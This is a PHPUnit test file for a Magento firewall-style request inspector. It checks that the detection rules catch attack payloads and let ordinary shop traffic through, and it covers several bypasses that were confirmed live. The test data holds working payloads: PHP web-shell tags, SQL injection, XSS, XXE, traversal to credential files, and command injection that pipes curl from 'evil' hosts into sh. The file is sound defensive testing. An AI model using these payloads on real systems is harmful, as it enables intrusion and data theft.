<?php
declare(strict_types=1);

namespace ReliantUs\MageSentinelShield\Test\Unit\Model\Inspector;

use ReliantUs\MageSentinelShield\Model\Inspector\Normalizer;
use ReliantUs\MageSentinelShield\Model\Inspector\RequestInspector;
use ReliantUs\MageSentinelShield\Model\Inspector\SignatureLibrary as S;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

class RequestInspectorTest extends TestCase
{
    private RequestInspector $inspector;

    protected function setUp(): void
    {
        $this->inspector = new RequestInspector(new Normalizer(), new S());
    }

    #[DataProvider('attackProvider')]
    public function testAttacksAreBlocked(string $surface, string $payload, string $expectedRule): void
    {
        $result = $this->inspector->inspectSurfaces([[$surface, $payload]]);
        $ids = array_column($result->getMatches(), 'id');
        $this->assertContains($expectedRule, $ids, 'Matched: ' . implode(',', $ids));
        $this->assertGreaterThanOrEqual(10, $result->getScore());
    }

    public static function attackProvider(): array
    {
        return [
            'template directive (plain)' => [S::SURFACE_BODY, '{"styles":"{{var this.getTemplateFilter().filter(x)}}"}', 'TPL-001'],
            'template directive (json \\u escaped)' => [S::SURFACE_BODY, '{"a":"{{var this.x}}"}', 'TPL-001'],
            'template directive (double url-encoded)' => [S::SURFACE_QUERY, 'q=%257B%257Bblock%20class%3D%22x%22%7D%7D', 'TPL-001'],
            'template directive (full-width unicode)' => [S::SURFACE_POST, 'comment=｛｛var x｝｝', 'TPL-001'],
            'template directive (comment split)' => [S::SURFACE_BODY, '{{/**/css file="../../var/log/system.log"}}', 'TPL-001'],
            'template directive in header' => [S::SURFACE_HEADER, 'HTTP_X_FORWARDED_HOST: {{inlinecss file="x"}}', 'TPL-001'],
            'stylesmuggler stage 2, bracket keys in query' => [S::SURFACE_QUERY, 'styles%5Bfirst%5D=../var/report/abc&styles%5BgeneratorClass%5D=x', 'TPL-003'],
            'stylesmuggler stage 2, bracket keys in form post' => [S::SURFACE_POST, 'styles[with_resolved][0][_i_]=1', 'TPL-003'],
            'stylesmuggler stage 2, json object body' => [S::SURFACE_BODY, '{"query":"{a}","styles":{"first":"../var/report/abc"}}', 'TPL-003'],
            'serialized object, base64 cookie' => [S::SURFACE_COOKIE, 'v=' . base64_encode('O:8:"stdClass":1:{s:1:"a";i:1;}'), 'DES-001'],
            'serialized object, base64url cookie' => [S::SURFACE_COOKIE, 'v=' . rtrim(strtr(base64_encode('O:8:"stdClass":1:{s:1:"a";i:1;}'), '+/', '-_'), '='), 'DES-001'],
            'serialized object, hex cookie' => [S::SURFACE_COOKIE, 'v=' . bin2hex('O:8:"stdClass":0:{}'), 'DES-001'],
            'serialized object, gzip+base64 cookie' => [S::SURFACE_COOKIE, 'v=' . base64_encode((string)gzencode('O:8:"stdClass":0:{}')), 'DES-001'],
            'serialized object, zlib+base64 query' => [S::SURFACE_QUERY, 'v=' . rawurlencode(base64_encode((string)gzcompress('O:8:"stdClass":0:{}'))), 'DES-001'],
            'serialized object, base64 inside base64' => [S::SURFACE_COOKIE, 'v=' . base64_encode(base64_encode('O:8:"stdClass":0:{}')), 'DES-001'],
            'serialized object, JSON-escaped quotes' => [S::SURFACE_BODY, '{"x":"O:8:\\"stdClass\\":0:{}"}', 'DES-001'],
            'php tag, base64 body field' => [S::SURFACE_BODY, '{"x":"' . base64_encode('<?php system($_GET["c"]); ?>') . '"}', 'PHP-001'],
            'template directive, base64 query' => [S::SURFACE_QUERY, 'v=' . base64_encode('{{block class="x"}}'), 'TPL-001'],
            'php log poisoning in UA' => [S::SURFACE_HEADER, 'HTTP_USER_AGENT: <?php system($_GET["c"]); ?>', 'PHP-001'],
            'php short echo' => [S::SURFACE_BODY, '{"styles":"<?=`id`?>"}', 'PHP-001'],
            'php eval base64' => [S::SURFACE_POST, 'x=eval(base64_decode("ZWNobyAx"))', 'PHP-001'],
            'xxe' => [S::SURFACE_BODY, '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % x SYSTEM "http://a/b">%x;]>', 'XXE-001'],
            'traversal' => [S::SURFACE_QUERY, 'file=..%2f..%2f..%2fetc%2fpasswd', 'TRV-001'],
            'stream wrapper' => [S::SURFACE_BODY, '{"url":"phar://./x.jpg"}', 'TRV-001'],
            'sensitive file' => [S::SURFACE_QUERY, 'f=app/etc/env.php', 'TRV-002'],
            'object injection' => [S::SURFACE_COOKIE, 'x=O:8:"stdClass":1:{s:1:"a";i:1;}', 'DES-001'],
            'sqli union with comment' => [S::SURFACE_QUERY, "id=1'%20UNION/**/SELECT%20password%20FROM%20admin_user--", 'SQL-001'],
            // Query strings are form-encoded: a literal '+' means a space to the application (and to
            // PHP's own $_GET), same as %20, but rawurldecode() alone leaves '+' untouched. Space-as-'+'
            // versions of the same two payloads, confirming the \s+-dependent branches aren't dodged
            // just by picking the other, equally common way to encode a space in a query string.
            'sqli union, space encoded as + not %20' => [S::SURFACE_QUERY, 'q=1+UNION+SELECT+username,password+FROM+admin_user', 'SQL-001'],
            "sqli or-equals, space encoded as + not %20" => [S::SURFACE_QUERY, "id=1'+OR+'1'='1", 'SQL-001'],
            'sqli time based' => [S::SURFACE_BODY, '{"email":"a@b.c\' AND SLEEP(5)-- "}', 'SQL-001'],
            'svg onload skimmer' => [S::SURFACE_POST, 'review=<svg/onload=fetch("//x.y")>', 'XSS-001'],
            'script tag' => [S::SURFACE_QUERY, 'q=%3Cscript%3Ealert(1)%3C/script%3E', 'XSS-001'],
            'oob callback' => [S::SURFACE_BODY, '{"firstname":"x.abc123.oast.fun"}', 'OOB-001'],
            'scanner ua' => [S::SURFACE_HEADER, 'HTTP_USER_AGENT: sqlmap/1.8#stable', 'RCN-002'],
            'polyshell shell access' => [S::SURFACE_PATH, '/media/custom_options/quote/a/b/x.php', 'RCN-003'],
            'command injection' => [S::SURFACE_POST, 'name=x; curl -s http://evil/x | sh', 'CMD-001'],
            'command injection via query, space encoded as +' => [S::SURFACE_QUERY, 'x=test%3B+wget+http://evil.example/x', 'CMD-001'],
        ];
    }

    #[DataProvider('benignProvider')]
    public function testBenignTrafficIsNotBlocked(string $surface, string $payload): void
    {
        $result = $this->inspector->inspectSurfaces([[$surface, $payload]]);
        $this->assertLessThan(
            10,
            $result->getScore(),
            'False positive: ' . implode(',', array_column($result->getMatches(), 'id'))
        );
    }

    public static function benignProvider(): array
    {
        return [
            [S::SURFACE_QUERY, 'q=audio+system+(black)'],
            [S::SURFACE_QUERY, 'q=coffee filter (paper)&product_list_order=price'],
            [S::SURFACE_QUERY, 'q=medieval (costume)'],
            [S::SURFACE_QUERY, 'q=union jack t-shirt select size'],
            // '+' is converted to a space for signature matching on this surface; make sure an
            // ordinary search query that is full of them doesn't turn into a false positive.
            [S::SURFACE_QUERY, 'q=audio+system+%2B+subwoofer+(black)&price_from=100'],
            [S::SURFACE_POST, "review=I'd buy it again - 5/5. Select size from the options; works great!"],
            [S::SURFACE_POST, 'login[username]=jane.o\'reilly@example.com&login[password]=P@ss{word}1!'],
            [S::SURFACE_BODY, '{"query":"{ products(filter: {sku: {eq: \"24-MB01\"}}) { items { name sku price_range { minimum_price { final_price { value } } } } } }"}'],
            [S::SURFACE_BODY, '{"query":"mutation { generateCustomerToken(email: \"a@b.com\", password: \"x\") { token } }"}'],
            [S::SURFACE_BODY, '{"address":{"street":["1 O\'Connell St; Apt 4"],"city":"Dublin","telephone":"+353 1 234"}}'],
            [S::SURFACE_BODY, '{"cartItem":{"sku":"MH01","qty":1,"product_option":{"extension_attributes":{}}}}'],
            [S::SURFACE_PATH, '/women/tops-women/jackets-women.html'],
            [S::SURFACE_PATH, '/rest/default/V1/guest-carts/abc123/payment-information'],
            [S::SURFACE_HEADER, "HTTP_USER_AGENT: Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15\nHTTP_ACCEPT: text/html,application/xhtml+xml"],
            [S::SURFACE_COOKIE, 'PHPSESSID=abc; mage-messages=%5B%5D; section_data_ids=%7B%22cart%22%3A1712%7D; form_key=Xy12'],
            [S::SURFACE_QUERY, 'q=hair+styles+first+time&styles=modern&product_list_order=name'],
            [S::SURFACE_BODY, '{"query":"{ products(filter:{name:{match:\\"styles\\"}}){ items{ name } } }"}'],
            [S::SURFACE_PATH, '/this-is-a-very-long-product-url-key-for-a-widget-pack-of-twelve.html'],
            [S::SURFACE_COOKIE, 'PHPSESSID=' . str_repeat('a1b2c3d4e5', 3) . '; form_key=' . base64_encode("\x8f\x02\xd1\x7a\xc3\x55\x90\x1e\xb7\x4c\xe2\x09")],
            [S::SURFACE_QUERY, 'sku=' . hash('sha256', 'order-100000123') . '&token=' . md5('x')],
            [S::SURFACE_BODY, '{"cartItem":{"media_gallery_entry":{"content":{"base64_encoded_data":"' . base64_encode("\x89PNG\r\n\x1a\n" . str_repeat("\x8f\x02\xd1\x7a\xc3\x55\x90\x1e", 40)) . '","type":"image/png"}}}}'],
            [S::SURFACE_BODY, '{"note":"' . base64_encode('Please leave the parcel with the neighbour at number 12, thanks') . '"}'],
            [S::SURFACE_BODY, '{"query":"query { products(filter:{name:{match:\\"coat\\"}}) { items { name } } }"}'],
            [S::SURFACE_POST, 'comment=Use the code {SAVE10} at checkout, or javascript disabled mode'],
        ];
    }

    public function testRecoveryProbeScoresButDoesNotBlockAlone(): void
    {
        $result = $this->inspector->inspectSurfaces([[S::SURFACE_PATH, '/.git/config']]);
        $this->assertSame(['RCN-001'], array_column($result->getMatches(), 'id'));
        $this->assertSame(5, $result->getScore());
    }

    public function testSkippedCategoriesAreIgnoredForTrustedPrincipals(): void
    {
        $payload = '{"product":{"custom_attributes":[{"attribute_code":"description","value":"{{media url=\"wysiwyg/a.jpg\"}}"}]}}';
        $this->assertTrue($this->inspector->inspectSurfaces([[S::SURFACE_BODY, $payload]])->hasMatches());
        $this->assertFalse(
            $this->inspector->inspectSurfaces([[S::SURFACE_BODY, $payload]], [S::CATEGORY_TEMPLATE, S::CATEGORY_XSS])->hasMatches()
        );
    }

    public function testZeroBodyWindowSkipsBodyButKeepsOtherSurfaces(): void
    {
        $request = $this->postRequest('{"x":"' . str_repeat('a', 5000) . '"}');
        $surfaces = array_column($this->inspector->collectSurfaces($request, 0), 0);
        $this->assertNotContains(S::SURFACE_BODY, $surfaces);
        $this->assertContains(S::SURFACE_PATH, $surfaces);
        $this->assertContains(S::SURFACE_HEADER, $surfaces);
    }

    public function testOversizedBodyKeepsHeadAndTail(): void
    {
        $body = 'HEAD' . str_repeat('a', 200000) . '{{var this.getTemplateFilter()}}';
        $surfaces = $this->inspector->collectSurfaces($this->postRequest($body), 65536);
        $bodies = array_values(array_filter($surfaces, fn ($s) => $s[0] === S::SURFACE_BODY));
        $this->assertNotEmpty($bodies);
        $this->assertLessThanOrEqual(65536, strlen($bodies[0][1]));
        $this->assertStringStartsWith('HEAD', $bodies[0][1]);
        $this->assertTrue($this->inspector->inspectSurfaces($surfaces)->getScore() >= 10, 'payload padded past the window is still caught');
    }

    /**
     * Live-confirmed bypass: a head+tail-only split (no middle coverage) leaves a gap for any body
     * bigger than the window. A payload placed inside that gap - not at the very start or very end -
     * was invisible to every signature while the same payload at the head was still caught.
     */
    public function testPayloadInTheMiddleOfAnOversizedBodyIsStillCaught(): void
    {
        $max = 65536;
        $marker = ' UNION SELECT information_schema ';
        // Old behaviour: head = first $max/2 bytes, tail = last $max/2 bytes. Put the marker just
        // past the head window and well before the tail window begins.
        $half = intdiv($max, 2);
        $body = str_repeat('a', $half + 100) . $marker . str_repeat('b', $half + 100);

        $surfaces = $this->inspector->collectSurfaces($this->postRequest($body), $max);
        $this->assertTrue(
            $this->inspector->inspectSurfaces($surfaces)->hasMatches(),
            'a payload placed between the head and tail windows must still be caught'
        );
    }

    /**
     * Live-confirmed bypass: any Content-Type merely CONTAINING "multipart/form-data" (e.g. as a parameter of an
     * application/json header) switched raw-body inspection off, while GraphQL still parsed the body as JSON.
     */
    #[DataProvider('jsonContentTypeProvider')]
    public function testBodyIsInspectedUnlessTheMediaTypeIsReallyMultipart(string $contentType): void
    {
        $surfaces = $this->inspector->collectSurfaces($this->postRequest('{"x":"{{block class=\\"a\\"}}"}', $contentType), 65536);
        $this->assertContains(S::SURFACE_BODY, array_column($surfaces, 0));
        $this->assertTrue($this->inspector->inspectSurfaces($surfaces)->hasMatches());
    }

    public static function jsonContentTypeProvider(): array
    {
        return [
            'param named like multipart' => ['application/json; x=multipart/form-data'],
            'boundary param' => ['application/json; charset=utf-8; boundary=multipart/form-data'],
            'multipart in a later param, mixed case' => ['application/json;X=Multipart/Form-Data'],
            'not multipart at all' => ['text/plain; note=multipart/form-data'],
        ];
    }

    public function testRealMultipartBodyIsStillSkipped(): void
    {
        foreach (['multipart/form-data; boundary=----x', 'MULTIPART/FORM-DATA;boundary=x', ' multipart/form-data '] as $contentType) {
            $surfaces = $this->inspector->collectSurfaces($this->postRequest('binary upload bytes', $contentType), 65536);
            $this->assertNotContains(S::SURFACE_BODY, array_column($surfaces, 0), $contentType);
        }
    }

    /**
     * PHP turns spaces and dots in form field names into '_', so "{{block class=x}}=1" reaches $_POST as
     * "{{block_class"; \b after "block" never matches. Only the raw body still has the real name.
     */
    #[DataProvider('mangledKeyProvider')]
    public function testPayloadInAFormFieldNameIsCaughtInTheRawBody(string $rawBody, array $mangledPost, string $expectedRule): void
    {
        $request = $this->postRequest($rawBody, 'application/x-www-form-urlencoded; charset=UTF-8', $mangledPost);
        $ids = array_column($this->inspector->inspect($request, 65536)->getMatches(), 'id');
        $this->assertContains($expectedRule, $ids, 'Matched: ' . implode(',', $ids));
    }

    public static function mangledKeyProvider(): array
    {
        return [
            'template directive as field name' => ['%7B%7Bblock+class%3D%22a%22%7D%7D=1', ['{{block_class="a"}}' => '1'], 'TPL-001'],
            'php tag as field name' => ['%3C%3Fphp+system%28%24_GET%5Bc%5D%29%3B%3F%3E=1', ['<?php_system($_GET' => ['c]);?>' => '1']], 'PHP-001'],
            'sql keywords as field name, + as space' => ['1+UNION+SELECT+password+FROM+admin_user--+=1', ['1_UNION_SELECT_password_FROM_admin_user--_' => '1'], 'SQL-001'],
        ];
    }

    public function testBenignFormPostDoesNotMatchInTheRawBody(): void
    {
        $body = 'login%5Busername%5D=jane%40example.com&login%5Bpassword%5D=P%40ss%7Bword%7D1%21&q=audio+system+%28black%29';
        $post = ['login' => ['username' => 'jane@example.com', 'password' => 'P@ss{word}1!'], 'q' => 'audio system (black)'];
        $request = $this->postRequest($body, 'application/x-www-form-urlencoded', $post);
        $this->assertFalse($this->inspector->inspect($request, 65536)->hasMatches());
    }

    private function postRequest(string $body, string $contentType = 'application/json', array $post = []): \Magento\Framework\App\Request\Http
    {
        $server = ['QUERY_STRING' => '', 'HTTP_USER_AGENT' => 'Integration/1.0', 'HTTP_COOKIE' => ''];
        $request = $this->createStub(\Magento\Framework\App\Request\Http::class);
        $request->method('getRequestUri')->willReturn('/rest/V1/products');
        $request->method('getServer')->willReturnCallback(fn ($key = null) => $key === null ? $server : ($server[$key] ?? null));
        $request->method('getPost')->willReturn($post);
        $request->method('getMethod')->willReturn('POST');
        $request->method('getHeader')->willReturnCallback(fn ($name) => $name === 'Content-Type' ? $contentType : null);
        $request->method('getContent')->willReturn($body);
        return $request;
    }
}
